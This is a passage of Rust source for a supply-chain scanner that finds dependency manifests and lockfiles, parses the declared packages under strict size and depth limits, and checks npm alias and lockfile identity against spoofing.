//! `tirith ecosystem scan` — supply-chain risk scan of a project's dependency
//! manifests. The directory-level companion to [`crate::package_risk`]: it
//! discovers every dependency a project *declares* and scores each with the
//! same deterministic factor engine (no model, reproducible by hand).
//!
//! It discovers manifests via a bounded walk, parses declared dependencies
//! (parsers never execute the manifest or reach the network), scores each
//! through [`package_risk::score_package`] (with an opt-in `--online`
//! registry pass), and folds in slopsquat detection — see [`slopsquat`].
//!
//! Output is a [`Verdict`] of [`Finding`]s like the detection engine
//! (explainable, audit-loggable, policy-aware), reusing the existing
//! package-supply-chain [`RuleId`]s rather than inventing new ones.
//!
//! Every function is pure and total except the filesystem walk and the
//! opt-in registry fetch; given the same inputs the verdict is reproducible.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};

use serde::Serialize;

use crate::osv_correlation::OsvLookupState;
use crate::package_risk::{
    self, ApiSignals, ContentSignals, NameVsPopular, PackageSignals, RiskBreakdown,
};
use crate::threatdb::{Ecosystem, PackageThreatAssessment, ThreatDb};
use crate::verdict::{Action, Evidence, Finding, RuleId, Severity, Timings, Verdict};
use crate::version_intent::VersionIntent;

/// Maximum directory depth the manifest walk descends.
pub const MAX_WALK_DEPTH: usize = 6;

/// Hard cap on directory entries examined during the walk.
pub const MAX_WALK_ENTRIES: usize = 50_000;

/// Hard cap on declared dependencies scored in a single run. Excess is still
/// parsed; scoring stops at the cap and the summary records the truncation.
pub const MAX_DEPENDENCIES: usize = 5_000;

/// Default cap on installed-tree entries (one entry = one installed package
/// directory). Configurable via `--max-installed-entries`; `0` means unbounded.
pub const DEFAULT_MAX_INSTALLED_ENTRIES: usize = 5_000;

/// Per-file byte cap for any manifest / lockfile / installed metadata read
/// (repo-0277). Reads go through a `limit + 1` bounded reader from a single
/// open handle, so an oversized hostile manifest is rejected BEFORE its bytes
/// are fully allocated, without a metadata-check-then-read race.
pub const MAX_MANIFEST_BYTES: u64 = 32 * 1024 * 1024;

/// Aggregate byte budget across every manifest read in one scan (repo-0277).
/// Per-file caps alone still allow thousands of at-cap files; the aggregate
/// budget turns a padded repository into a coverage gap instead of an OOM.
pub const MAX_SCAN_READ_BYTES: u64 = 256 * 1024 * 1024;

/// Depth cap for recursive `requirements*.txt` include resolution
/// (repo-0275). Cycles and include bombs are rejected past it.
pub const MAX_REQUIREMENTS_INCLUDE_DEPTH: usize = 8;

/// Total cap on requirements includes resolved in one scan (repo-0275).
pub const MAX_REQUIREMENTS_INCLUDES: usize = 64;

/// Depth cap for the nested `node_modules` walk (repo-0274).
pub const MAX_NESTED_NODE_MODULES_DEPTH: usize = 16;

/// Why a manifest-sized read failed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum BoundedReadError {
    /// The file exceeded the per-file cap (only `limit + 1` bytes were read).
    Oversized,
    /// Open or read failed.
    Io,
}

/// Read a manifest through a single opened handle with a strict `limit + 1`
/// reader: the cap is enforced DURING the read, never by a
/// metadata-check-then-read race, and an oversized file is never fully
/// materialized (repo-0277).
fn read_manifest_bounded(path: &Path) -> Result<String, BoundedReadError> {
    use std::io::Read as _;
    let file = std::fs::File::open(path).map_err(|_| BoundedReadError::Io)?;
    let mut buf = Vec::new();
    file.take(MAX_MANIFEST_BYTES + 1)
        .read_to_end(&mut buf)
        .map_err(|_| BoundedReadError::Io)?;
    if buf.len() as u64 > MAX_MANIFEST_BYTES {
        return Err(BoundedReadError::Oversized);
    }
    String::from_utf8(buf).map_err(|_| BoundedReadError::Io)
}

/// The shared aggregate read budget for one scan (repo-0277). Every
/// manifest-sized read charges its byte length here; when the budget is
/// exhausted, later manifests are not read at all and the scan reports a
/// coverage gap instead of allocating without bound.
struct ScanReadBudget {
    remaining: u64,
    exhausted_reported: bool,
}

impl ScanReadBudget {
    fn new() -> Self {
        Self {
            remaining: MAX_SCAN_READ_BYTES,
            exhausted_reported: false,
        }
    }

    /// Charge `bytes`; `false` when the aggregate budget is now exhausted.
    fn charge(&mut self, bytes: u64) -> bool {
        if bytes > self.remaining {
            self.remaining = 0;
            return false;
        }
        self.remaining -= bytes;
        true
    }

    /// Whether the budget is already exhausted (skip the read entirely).
    fn exhausted(&self) -> bool {
        self.remaining == 0
    }
}

/// Build the policy-aware [`RuleId::AnalysisIncomplete`] findings for
/// ecosystem-scan coverage gaps (repo-0273/repo-0381): each gap is a finding
/// whose severity follows the policy's per-gap-kind action and
/// `scan.require_complete`, mirroring the artifact coverage contract so a
/// truncated or partly-unreadable scan can never report Allow by default and
/// blocks outright under fail-closed profiles.
fn ecosystem_coverage_gap_findings(
    gaps: &[crate::scan::CoverageGap],
    policy: Option<&crate::policy::Policy>,
) -> Vec<Finding> {
    use crate::policy::GapAction;
    gaps.iter()
        .map(|gap| {
            let configured = policy
                .map(|p| p.scan.action_for_gap_kind(gap.kind))
                .unwrap_or(GapAction::Warn);
            let must_fail =
                policy.is_some_and(|p| p.scan.require_complete) || configured == GapAction::Fail;
            let severity = if must_fail {
                Severity::High
            } else {
                // A coverage gap must never be invisible: floored to Warn even
                // when the policy's gap action is Ignore.
                Severity::Medium
            };
            let location = gap.location.to_string();
            Finding {
                rule_id: RuleId::AnalysisIncomplete,
                severity,
                title: "Ecosystem scan incomplete".to_string(),
                description: format!(
                    "Part of the dependency scan was not analyzed ({}): {}. Potentially relevant \
                     packages or manifests were omitted, so a clean result is not provably \
                     complete.",
                    gap.kind.as_str(),
                    location
                ),
                evidence: vec![Evidence::Text {
                    detail: format!("{} ({})", location, gap.kind.as_str()),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }
        })
        .collect()
}

/// Directory names never descended into — build output and vendored trees hold
/// installed content, not declared manifests, and would dominate the walk.
const SKIP_DIRS: &[&str] = &[
    "node_modules",
    "target",
    ".git",
    "vendor",
    "site-packages",
    "dist",
    "build",
    ".venv",
    "venv",
    "__pycache__",
    ".tox",
    ".mypy_cache",
    ".cargo",
];

/// A dependency-manifest file format `ecosystem scan` understands.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ManifestKind {
    /// npm `package.json` — `dependencies` + `devDependencies` maps.
    NpmPackageJson,
    /// npm `package-lock.json` — the fully-resolved tree (covers transitives).
    NpmPackageLock,
    /// Python `requirements.txt` — one requirement specifier per line.
    PyRequirementsTxt,
    /// Python `pyproject.toml` — PEP 621 + Poetry dependency tables.
    PyPyprojectToml,
    /// Python `poetry.lock` — Poetry's resolved lockfile (exact versions).
    PyPoetryLock,
    /// Rust `Cargo.toml` — `[dependencies]` and friends.
    CargoToml,
    /// Go `go.mod` — `require` directives.
    GoMod,
    /// Ruby `Gemfile` — `gem "name"` directives.
    RubyGemfile,
}

impl ManifestKind {
    /// The ecosystem a manifest of this kind declares packages for.
    pub fn ecosystem(self) -> Ecosystem {
        match self {
            ManifestKind::NpmPackageJson | ManifestKind::NpmPackageLock => Ecosystem::Npm,
            ManifestKind::PyRequirementsTxt
            | ManifestKind::PyPyprojectToml
            | ManifestKind::PyPoetryLock => Ecosystem::PyPI,
            ManifestKind::CargoToml => Ecosystem::Crates,
            ManifestKind::GoMod => Ecosystem::Go,
            ManifestKind::RubyGemfile => Ecosystem::RubyGems,
        }
    }

    /// A stable, human / machine label for the manifest format.
    pub fn label(self) -> &'static str {
        match self {
            ManifestKind::NpmPackageJson => "package.json",
            ManifestKind::NpmPackageLock => "package-lock.json",
            ManifestKind::PyRequirementsTxt => "requirements.txt",
            ManifestKind::PyPyprojectToml => "pyproject.toml",
            ManifestKind::PyPoetryLock => "poetry.lock",
            ManifestKind::CargoToml => "Cargo.toml",
            ManifestKind::GoMod => "go.mod",
            ManifestKind::RubyGemfile => "Gemfile",
        }
    }

    /// Classify a file name as a known manifest, if it is one.
    /// `requirements.txt` matching is loosened to any `requirements*.txt`.
    pub fn from_file_name(name: &str) -> Option<ManifestKind> {
        match name {
            "package.json" => Some(ManifestKind::NpmPackageJson),
            "package-lock.json" => Some(ManifestKind::NpmPackageLock),
            "pyproject.toml" => Some(ManifestKind::PyPyprojectToml),
            "poetry.lock" => Some(ManifestKind::PyPoetryLock),
            "Cargo.toml" => Some(ManifestKind::CargoToml),
            "go.mod" => Some(ManifestKind::GoMod),
            "Gemfile" => Some(ManifestKind::RubyGemfile),
            other => {
                if other.starts_with("requirements") && other.ends_with(".txt") {
                    Some(ManifestKind::PyRequirementsTxt)
                } else {
                    None
                }
            }
        }
    }
}

/// A discovered manifest file on disk.
#[derive(Debug, Clone)]
pub struct DiscoveredManifest {
    /// Absolute or scan-root-relative path to the manifest file.
    pub path: PathBuf,
    /// Which manifest format it is.
    pub kind: ManifestKind,
}

/// Walk `root` and return every dependency manifest found, bounded by
/// [`MAX_WALK_DEPTH`] and [`MAX_WALK_ENTRIES`]. [`SKIP_DIRS`] are not
/// descended; reads only directory entries, never file content. A file `root`
/// returns that single manifest. Result is sorted by path for determinism.
pub fn discover_manifests(root: &Path) -> Vec<DiscoveredManifest> {
    discover_manifests_with_gaps(root).0
}

/// [`discover_manifests`] plus the coverage gaps the walk hit (repo-0273):
/// reaching the entry cap or the depth cap is reported, never silent, so a
/// manifest hidden beyond a limit cannot produce a clean-looking scan.
pub fn discover_manifests_with_gaps(
    root: &Path,
) -> (Vec<DiscoveredManifest>, Vec<crate::scan::CoverageGap>) {
    use crate::scan::{CoverageGap, CoverageGapKind};

    let mut found: Vec<DiscoveredManifest> = Vec::new();
    let mut gaps: Vec<CoverageGap> = Vec::new();

    // A file root: classify it directly.
    if root.is_file() {
        if let Some(kind) = root
            .file_name()
            .and_then(|n| n.to_str())
            .and_then(ManifestKind::from_file_name)
        {
            found.push(DiscoveredManifest {
                path: root.to_path_buf(),
                kind,
            });
        }
        return (found, gaps);
    }

    // Iterative walk with an explicit work stack (no recursion, so depth is a
    // hard bound and a deep tree cannot blow the stack). Sorted before return.
    let mut examined = 0usize;
    let mut queue: Vec<(PathBuf, usize)> = vec![(root.to_path_buf(), 0)];
    let mut depth_capped = false;
    while let Some((dir, depth)) = queue.pop() {
        let entries = match std::fs::read_dir(&dir) {
            Ok(e) => e,
            Err(_) => continue,
        };
        for entry in entries.flatten() {
            examined += 1;
            if examined > MAX_WALK_ENTRIES {
                gaps.push(CoverageGap {
                    location: crate::location::SubjectLocation::installed(root),
                    kind: CoverageGapKind::EntryCountCapped,
                    sha256: None,
                });
                found.sort_by(|a, b| a.path.cmp(&b.path));
                if depth_capped {
                    gaps.push(CoverageGap {
                        location: crate::location::SubjectLocation::installed(root),
                        kind: CoverageGapKind::Truncated,
                        sha256: None,
                    });
                }
                return (found, gaps);
            }
            let path = entry.path();
            let Ok(file_type) = entry.file_type() else {
                continue;
            };
            if file_type.is_dir() {
                let name = entry.file_name();
                let name = name.to_string_lossy();
                if SKIP_DIRS.iter().any(|d| *d == name) {
                    continue;
                }
                if depth < MAX_WALK_DEPTH {
                    queue.push((path, depth + 1));
                } else {
                    depth_capped = true;
                }
            } else if file_type.is_file() {
                if let Some(kind) = entry
                    .file_name()
                    .to_str()
                    .and_then(ManifestKind::from_file_name)
                {
                    found.push(DiscoveredManifest { path, kind });
                }
            }
        }
    }

    found.sort_by(|a, b| a.path.cmp(&b.path));
    if depth_capped {
        gaps.push(CoverageGap {
            location: crate::location::SubjectLocation::installed(root),
            kind: CoverageGapKind::Truncated,
            sha256: None,
        });
    }
    (found, gaps)
}

/// One dependency a manifest declares.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DeclaredDependency {
    /// The canonical security target. For an npm alias this is the package to
    /// be resolved, never the harmless-looking alias key.
    pub name: String,
    /// Presentation-only npm alias from the manifest, when present. Security
    /// lookups, allowlists, risk scoring, and online resolution use `name`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub alias: Option<String>,
    /// The ecosystem the manifest is for.
    #[serde(serialize_with = "serialize_ecosystem")]
    pub ecosystem: Ecosystem,
    /// How the version / version-range was written, when the manifest gives one.
    /// Serializes as the version string (or is omitted when unspecified), so the
    /// JSON shape is unchanged from the prior `Option<String>` field; the typed
    /// form lets the threat assessment tell an exact pin from a range.
    #[serde(
        serialize_with = "serialize_version_intent",
        skip_serializing_if = "version_intent_is_unspecified"
    )]
    pub version: VersionIntent,
    /// Whether the manifest declares this as a development-only dependency.
    pub dev: bool,
}

fn serialize_ecosystem<S: serde::Serializer>(eco: &Ecosystem, s: S) -> Result<S::Ok, S::Error> {
    s.serialize_str(&eco.to_string())
}

/// Serialize a [`VersionIntent`] as the original version string, preserving the
/// JSON shape of the former `version: Option<String>` field. `Unspecified` is
/// skipped via [`version_intent_is_unspecified`], so this only runs for the
/// other variants (which all have a string form).
fn serialize_version_intent<S: serde::Serializer>(
    intent: &VersionIntent,
    s: S,
) -> Result<S::Ok, S::Error> {
    match intent.as_version_str() {
        Some(v) => s.serialize_str(v),
        // Unreachable in practice (Unspecified is skipped), but serialize a unit
        // rather than panic if the skip predicate is ever bypassed.
        None => s.serialize_none(),
    }
}

/// Skip predicate matching the old `Option::is_none`: omit the field only when
/// no version was given.
fn version_intent_is_unspecified(intent: &VersionIntent) -> bool {
    matches!(intent, VersionIntent::Unspecified)
}

/// Parse a manifest's text into the dependencies it declares. Total, never
/// panics. `Some(deps)` (possibly empty) means it parsed; `None` means the
/// manifest is malformed (a structured JSON/TOML that could not be parsed).
/// Line-based formats have no malformed state and always return `Some`.
pub fn parse_manifest(kind: ManifestKind, text: &str) -> Option<Vec<DeclaredDependency>> {
    match kind {
        ManifestKind::NpmPackageJson => parse_package_json(text),
        ManifestKind::NpmPackageLock => parse_package_lock(text),
        ManifestKind::PyRequirementsTxt => Some(parse_requirements_txt_ex(text).deps),
        ManifestKind::PyPyprojectToml => parse_pyproject_toml(text),
        ManifestKind::PyPoetryLock => parse_poetry_lock(text),
        ManifestKind::CargoToml => parse_cargo_toml(text),
        ManifestKind::GoMod => Some(parse_go_mod(text)),
        ManifestKind::RubyGemfile => Some(parse_gemfile(text)),
    }
}

/// The detailed outcome of parsing one manifest (repo-0275): besides the
/// assessed dependencies, the sources that need follow-up — requirements
/// includes to resolve from the verified project root, and direct URL/VCS
/// references whose non-registry source must surface as a coverage gap even
/// when the package NAME could still be assessed.
#[derive(Debug, Default)]
pub(crate) struct ManifestParseDetails {
    pub deps: Vec<DeclaredDependency>,
    /// `-r` / `--requirement` include targets (as written, to be resolved
    /// against the including manifest's directory).
    pub includes: Vec<String>,
    /// Direct URL/VCS dependency sources (as written). Every one is a
    /// coverage gap; when a package name was extractable it was ALSO assessed.
    pub unsupported_sources: Vec<String>,
}

/// [`parse_manifest`] plus the follow-up source channel. Pure: no I/O —
/// include resolution happens in the collector, which owns the verified root.
pub(crate) fn parse_manifest_detailed(
    kind: ManifestKind,
    text: &str,
) -> Option<ManifestParseDetails> {
    if kind == ManifestKind::PyRequirementsTxt {
        let parsed = parse_requirements_txt_ex(text);
        return Some(ManifestParseDetails {
            deps: parsed.deps,
            includes: parsed.includes,
            unsupported_sources: parsed.unsupported_sources,
        });
    }
    parse_manifest(kind, text).map(|deps| ManifestParseDetails {
        deps,
        includes: Vec::new(),
        unsupported_sources: Vec::new(),
    })
}

/// npm `package.json`: `dependencies`, `devDependencies`, `optionalDependencies`,
/// `peerDependencies`. `devDependencies` are tagged `dev = true`. `None` on
/// invalid JSON.
fn parse_package_json(text: &str) -> Option<Vec<DeclaredDependency>> {
    let json = serde_json::from_str::<serde_json::Value>(text).ok()?;
    let mut out = Vec::new();
    for (field, dev) in [
        ("dependencies", false),
        ("optionalDependencies", false),
        ("peerDependencies", false),
        ("devDependencies", true),
    ] {
        if let Some(map) = json.get(field).and_then(|v| v.as_object()) {
            for (name, ver) in map {
                let declared_name = name.trim();
                if declared_name.is_empty() {
                    continue;
                }
                let raw_spec = ver.as_str().filter(|s| !s.is_empty());
                let (security_name, alias, version) = match raw_spec
                    .and_then(|spec| spec.strip_prefix("npm:"))
                    .and_then(split_npm_name_version)
                {
                    Some((target_name, target_version)) => (
                        target_name.to_string(),
                        Some(declared_name.to_string()),
                        target_version
                            .map(npm_manifest_intent)
                            .unwrap_or(VersionIntent::Unspecified),
                    ),
                    // package.json declares a semver range/version (not fully
                    // parsed for npm). A full bare version (`1.2.3`) is an exact
                    // pin; a PARTIAL bare version (`1`, `1.2`) is an X-range, not
                    // a too-narrow exact; explicit ranges stay unresolved.
                    None => (
                        declared_name.to_string(),
                        None,
                        raw_spec
                            .map(npm_manifest_intent)
                            .unwrap_or(VersionIntent::Unspecified),
                    ),
                };
                out.push(DeclaredDependency {
                    name: security_name,
                    alias,
                    ecosystem: Ecosystem::Npm,
                    version,
                    dev,
                });
            }
        }
    }
    Some(out)
}

/// Split an npm package target into registry name and optional version. Scoped
/// names consume the first `@` only after `@scope/`; unscoped names split on
/// their first `@`. This is shared by command and manifest alias handling so
/// `safe@npm:knownbad@1.2.3` and `"safe":"npm:knownbad@1.2.3"` resolve to the
/// same security identity.
pub(crate) fn split_npm_name_version(spec: &str) -> Option<(&str, Option<&str>)> {
    if spec.is_empty() {
        return None;
    }
    let (name, version) = if spec.starts_with('@') {
        let slash_pos = spec.find('/')?;
        let after_scope = &spec[slash_pos + 1..];
        if let Some(at_pos) = after_scope.find('@') {
            let name_end = slash_pos + 1 + at_pos;
            let version = &after_scope[at_pos + 1..];
            (&spec[..name_end], (!version.is_empty()).then_some(version))
        } else {
            (spec, None)
        }
    } else if let Some(at_pos) = spec.find('@') {
        let version = &spec[at_pos + 1..];
        (&spec[..at_pos], (!version.is_empty()).then_some(version))
    } else {
        (spec, None)
    };
    (!name.is_empty()).then_some((name, version))
}

/// Classify an npm `package.json` version requirement. node-semver treats a full
/// bare version (`1.2.3`) as an exact pin but a PARTIAL bare version as an X-range
/// (`1` == `1.x.x`, `1.2` == `1.2.x`); explicit operators stay unresolved. This
/// keeps a partial spec from being mistaken for a too-narrow exact match.
pub(crate) fn npm_manifest_intent(spec: &str) -> VersionIntent {
    if let Some(range) = npm_partial_xrange(spec.trim()) {
        VersionIntent::from_pep440_specifier(&range)
    } else {
        VersionIntent::from_npm_version(spec)
    }
}

/// Map an npm PARTIAL version (`1`, `1.2`) to an explicit `>=lo,<hi` X-range, or
/// `None` for a full `x.y.z` version (an exact pin) or any prerelease/build tail.
fn npm_partial_xrange(v: &str) -> Option<String> {
    if v.contains('-') || v.contains('+') {
        return None;
    }
    let body = v.strip_prefix(['v', 'V']).unwrap_or(v);
    let nums: Vec<u64> = body
        .split('.')
        .map(|s| s.parse::<u64>().ok())
        .collect::<Option<_>>()?;
    // `checked_add` so a pathological segment (`18446744073709551615`) returns None
    // (and the strict npm parser leaves it unresolved) instead of overflowing: a
    // panic in debug, or a bogus `>=MAX,<0` range in release that would never match.
    match nums.as_slice() {
        [major] => major
            .checked_add(1)
            .map(|hi| format!(">={major}.0.0,<{hi}.0.0")),
        [major, minor] => minor
            .checked_add(1)
            .map(|hi| format!(">={major}.{minor}.0,<{major}.{hi}.0")),
        _ => None,
    }
}

/// npm `package-lock.json`: the fully-resolved tree. v2/v3 keys `packages` by
/// install path; v1 keys `dependencies` by name. Both are read to cover the
/// transitive closure.
fn parse_package_lock(text: &str) -> Option<Vec<DeclaredDependency>> {
    let json = serde_json::from_str::<serde_json::Value>(text).ok()?;
    let mut seen: BTreeSet<(String, Option<String>)> = BTreeSet::new();
    let mut out = Vec::new();

    // lockfile v2 / v3 — `packages` keyed by install path.
    if let Some(packages) = json.get("packages").and_then(|v| v.as_object()) {
        // npm aliases are declared on the root/parent package. The installed
        // leaf's `name` field is optional (npm ci accepts a generated lock with
        // it absent), so derive alias identity from those declarations and the
        // path Node would resolve for that parent. Contradictory metadata is a
        // malformed lock, never a reason to fall back to the harmless alias.
        let aliases = npm_lock_alias_claims(packages)?;
        for (path_key, meta) in packages {
            // The root package is keyed by the empty string — skip it.
            let Some(installed_name) = package_lock_name_from_path(path_key) else {
                continue;
            };
            let (name, alias, version) =
                npm_lock_v2_identity(path_key, &installed_name, meta, aliases.get(path_key))?;
            let dev = meta.get("dev").and_then(|v| v.as_bool()).unwrap_or(false);
            if seen.insert((name.clone(), version.clone())) {
                out.push(DeclaredDependency {
                    name,
                    alias,
                    ecosystem: Ecosystem::Npm,
                    // A lockfile pins a concrete resolved version.
                    version: lock_version_intent(version),
                    dev,
                });
            }
        }
    }

    // lockfile v1 — `dependencies` keyed by name (recursively nested).
    if let Some(deps) = json.get("dependencies").and_then(|v| v.as_object()) {
        collect_lock_v1_deps(deps, &mut seen, &mut out);
    }

    Some(out)
}

/// Most lockfile entries retained by [`npm_lock_integrity_index`]. A lockfile
/// is attacker-influenced input, so the index it produces is bounded.
const MAX_LOCK_INTEGRITY_ENTRIES: usize = 8192;

/// Index a `package-lock.json` by resolved `(registry name, version)` to its
/// recorded `integrity` string (C13).
///
/// Separate from [`parse_package_lock`] on purpose: that function answers "what
/// does this project depend on", which every ecosystem scan needs, while this
/// one answers "what bytes did the lockfile pin for that exact version", which
/// only the provenance comparison needs. Entries with no `integrity` are simply
/// absent from the index; absence is "not recorded", never "mismatch".
///
/// Identity comes from the same resolver the dependency parser uses, so an
/// aliased entry indexes under the TARGET package rather than the alias, and a
/// leaf `name` that contradicts its install path cannot re-key the entry. That
/// last part is what keeps the index honest: trusting `meta.name` outright let
/// a crafted lockfile put `"name": "lodash"` on `node_modules/evil`, so the
/// attacker's digest was compared against lodash while the real `evil` entry
/// went unrecorded and therefore unchecked.
///
/// Contradictory identity metadata is a malformed lockfile, not a reason to
/// index part of it: the whole index is empty in that case, which reads as
/// "nothing recorded" rather than as agreement.
pub fn npm_lock_integrity_index(text: &str) -> BTreeMap<(String, String), String> {
    let mut index = BTreeMap::new();
    let Ok(json) = serde_json::from_str::<serde_json::Value>(text) else {
        return index;
    };

    if let Some(packages) = json.get("packages").and_then(|value| value.as_object()) {
        let Some(aliases) = npm_lock_alias_claims(packages) else {
            return BTreeMap::new();
        };
        for (path_key, meta) in packages {
            let Some(installed_name) = package_lock_name_from_path(path_key) else {
                continue;
            };
            let Some((name, _alias, _version)) =
                npm_lock_v2_identity(path_key, &installed_name, meta, aliases.get(path_key))
            else {
                return BTreeMap::new();
            };
            insert_lock_integrity(&mut index, &name, meta);
        }
    }

    if let Some(dependencies) = json.get("dependencies").and_then(|value| value.as_object()) {
        collect_lock_v1_integrity(dependencies, &mut index);
    }

    index
}

fn collect_lock_v1_integrity(
    dependencies: &serde_json::Map<String, serde_json::Value>,
    index: &mut BTreeMap<(String, String), String>,
) {
    for (declared_name, meta) in dependencies {
        let (name, _alias, _version) = npm_lock_identity(declared_name.trim(), meta);
        insert_lock_integrity(index, &name, meta);
        if let Some(nested) = meta.get("dependencies").and_then(|value| value.as_object()) {
            collect_lock_v1_integrity(nested, index);
        }
    }
}

fn insert_lock_integrity(
    index: &mut BTreeMap<(String, String), String>,
    name: &str,
    meta: &serde_json::Value,
) {
    if index.len() >= MAX_LOCK_INTEGRITY_ENTRIES {
        return;
    }
    let Some(version) = meta.get("version").and_then(|value| value.as_str()) else {
        return;
    };
    // An alias records `npm:target@version`; the resolved version is the tail.
    let version = version
        .strip_prefix("npm:")
        .and_then(split_npm_name_version)
        .and_then(|(_, version)| version)
        .unwrap_or(version);
    let Some(integrity) = meta.get("integrity").and_then(|value| value.as_str()) else {
        return;
    };
    if name.is_empty() || version.is_empty() || integrity.trim().is_empty() {
        return;
    }
    // First write wins. A v2 lockfile carries both `packages` and the legacy
    // `dependencies` mirror, and only the `packages` pass corroborates identity
    // against the install path. Overwriting would let the uncorroborated mirror
    // replace an entry the hardened pass already resolved.
    index
        .entry((name.to_string(), version.to_string()))
        .or_insert_with(|| integrity.trim().to_string());
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct NpmLockAliasClaim {
    target_name: String,
    selectors: BTreeSet<String>,
}

/// Build the authoritative alias identity for each installed path from the
/// root/parent dependency maps. A parent resolves its dependency by looking in
/// its own `node_modules` and then each ancestor, matching Node's lookup order.
/// Required aliases with no installed leaf, or two parents resolving one leaf
/// to different registry targets, make the lock internally contradictory.
fn npm_lock_alias_claims(
    packages: &serde_json::Map<String, serde_json::Value>,
) -> Option<BTreeMap<String, NpmLockAliasClaim>> {
    let mut claims = BTreeMap::<String, NpmLockAliasClaim>::new();

    for (parent_path, meta) in packages {
        for (field, required) in [
            ("dependencies", true),
            ("devDependencies", true),
            ("optionalDependencies", false),
            ("peerDependencies", false),
        ] {
            let Some(dependencies) = meta.get(field).and_then(|value| value.as_object()) else {
                continue;
            };
            for (alias, value) in dependencies {
                let spec = value.as_str()?;
                let Some(target_spec) = spec.strip_prefix("npm:") else {
                    continue;
                };
                let (target_name, selector) = split_npm_name_version(target_spec)?;
                if !npm_registry_name_is_structurally_safe(alias)
                    || !npm_registry_name_is_structurally_safe(target_name)
                {
                    return None;
                }
                let Some(installed_path) =
                    npm_resolved_dependency_path(packages, parent_path, alias)
                else {
                    if required {
                        return None;
                    }
                    continue;
                };

                match claims.get_mut(&installed_path) {
                    Some(existing) if existing.target_name != target_name => return None,
                    Some(existing) => {
                        if let Some(selector) = selector {
                            existing.selectors.insert(selector.to_string());
                        }
                    }
                    None => {
                        let mut selectors = BTreeSet::new();
                        if let Some(selector) = selector {
                            selectors.insert(selector.to_string());
                        }
                        claims.insert(
                            installed_path,
                            NpmLockAliasClaim {
                                target_name: target_name.to_string(),
                                selectors,
                            },
                        );
                    }
                }
            }
        }
    }

    Some(claims)
}

fn npm_registry_name_is_structurally_safe(name: &str) -> bool {
    if name.is_empty()
        || name.len() > 214
        || name.trim() != name
        || name.contains('\\')
        || name.chars().any(char::is_control)
        || !is_plausible_package_name(name)
        || name.split('/').any(|part| part == "..")
    {
        return false;
    }
    if let Some(scoped) = name.strip_prefix('@') {
        let mut parts = scoped.split('/');
        matches!(
            (parts.next(), parts.next(), parts.next()),
            (Some(scope), Some(package), None)
                if !scope.is_empty()
                    && scope != "."
                    && !scope.contains('@')
                    && !package.is_empty()
                    && package != "."
                    && !package.contains('@')
        )
    } else {
        !name.contains('/') && !name.contains('@') && name != "."
    }
}

/// Resolve one dependency name from a package path using Node's ancestor
/// lookup order. This also handles workspace/link package paths (which do not
/// themselves start with `node_modules/`) by falling back to the root.
fn npm_resolved_dependency_path(
    packages: &serde_json::Map<String, serde_json::Value>,
    parent_path: &str,
    dependency_name: &str,
) -> Option<String> {
    let mut base = parent_path.trim_end_matches('/');
    loop {
        let candidate = if base.is_empty() {
            format!("node_modules/{dependency_name}")
        } else {
            format!("{base}/node_modules/{dependency_name}")
        };
        if packages.contains_key(&candidate) {
            return Some(candidate);
        }
        if base.is_empty() {
            return None;
        }
        base = match base.rfind("node_modules/") {
            Some(position) => base[..position].trim_end_matches('/'),
            None => "",
        };
    }
}

/// Resolve a v2/v3 installed package identity. Dependency-map alias claims are
/// authoritative; the optional leaf `name` is only corroboration. Exact alias
/// selectors must agree with the concrete resolved version, while ranges/tags
/// remain resolver-owned and are accepted with the leaf's pinned version.
fn npm_lock_v2_identity(
    path_key: &str,
    installed_name: &str,
    meta: &serde_json::Value,
    claim: Option<&NpmLockAliasClaim>,
) -> Option<(String, Option<String>, Option<String>)> {
    let raw_version = match meta.get("version") {
        Some(value) => Some(value.as_str()?.trim()),
        None => None,
    };
    let leaf_name = match meta.get("name") {
        Some(value) => Some(value.as_str()?.trim()),
        None => None,
    };

    if let Some(claim) = claim {
        if leaf_name.is_some_and(|name| name != claim.target_name) {
            return None;
        }
        let resolved = raw_version.filter(|version| !version.is_empty())?;
        if resolved.starts_with("npm:")
            || crate::version_intent::canonical_semver(
                resolved,
                crate::version_intent::SemverPrefix::OptionalV,
            )
            .is_none()
            || claim
                .selectors
                .iter()
                .any(|selector| !npm_alias_selector_accepts_resolved(selector, resolved))
        {
            return None;
        }
        return Some((
            claim.target_name.clone(),
            Some(installed_name.to_string()),
            Some(resolved.to_string()),
        ));
    }

    // Some legacy lock producers carry `npm:target@version` directly in the
    // leaf. It is self-describing, but any optional name must corroborate it.
    if let Some((target_name, target_version)) = raw_version
        .and_then(|version| version.strip_prefix("npm:"))
        .and_then(split_npm_name_version)
    {
        if !npm_registry_name_is_structurally_safe(target_name)
            || leaf_name.is_some_and(|name| name != target_name)
        {
            return None;
        }
        let target_version = target_version.filter(|version| !version.is_empty())?;
        crate::version_intent::canonical_semver(
            target_version,
            crate::version_intent::SemverPrefix::OptionalV,
        )?;
        return Some((
            target_name.to_string(),
            Some(installed_name.to_string()),
            Some(target_version.to_string()),
        ));
    }

    // Within node_modules, a differing leaf name denotes an alias and therefore
    // requires a matching parent/root declaration. Non-node_modules package
    // entries are workspaces, where `name` legitimately differs from the path.
    let is_installed_path = path_key == "node_modules" || path_key.contains("node_modules/");
    if is_installed_path && leaf_name.is_some_and(|name| name != installed_name) {
        return None;
    }
    let name = if is_installed_path {
        installed_name
    } else {
        leaf_name
            .filter(|name| !name.is_empty())
            .unwrap_or(installed_name)
    };
    Some((name.to_string(), None, raw_version.map(str::to_string)))
}

fn npm_alias_selector_accepts_resolved(selector: &str, resolved: &str) -> bool {
    use crate::version_intent::{canonical_semver, SemverPrefix};
    let exact_candidate = selector
        .trim()
        .strip_prefix('=')
        .map(str::trim)
        .unwrap_or_else(|| selector.trim());
    let Some(expected) = canonical_semver(exact_candidate, SemverPrefix::OptionalV) else {
        // npm ranges, partials, and tags are resolver-owned. The leaf still
        // must carry a concrete SemVer (validated by the caller).
        return true;
    };
    canonical_semver(resolved, SemverPrefix::OptionalV).is_some_and(|actual| actual == expected)
}

/// Map a lockfile's resolved version string to a [`VersionIntent`]. A lockfile
/// pins one concrete version, so a present value is `Resolved`; an absent one is
/// `Unspecified`.
fn lock_version_intent(version: Option<String>) -> VersionIntent {
    match version {
        Some(v) => VersionIntent::Resolved(v),
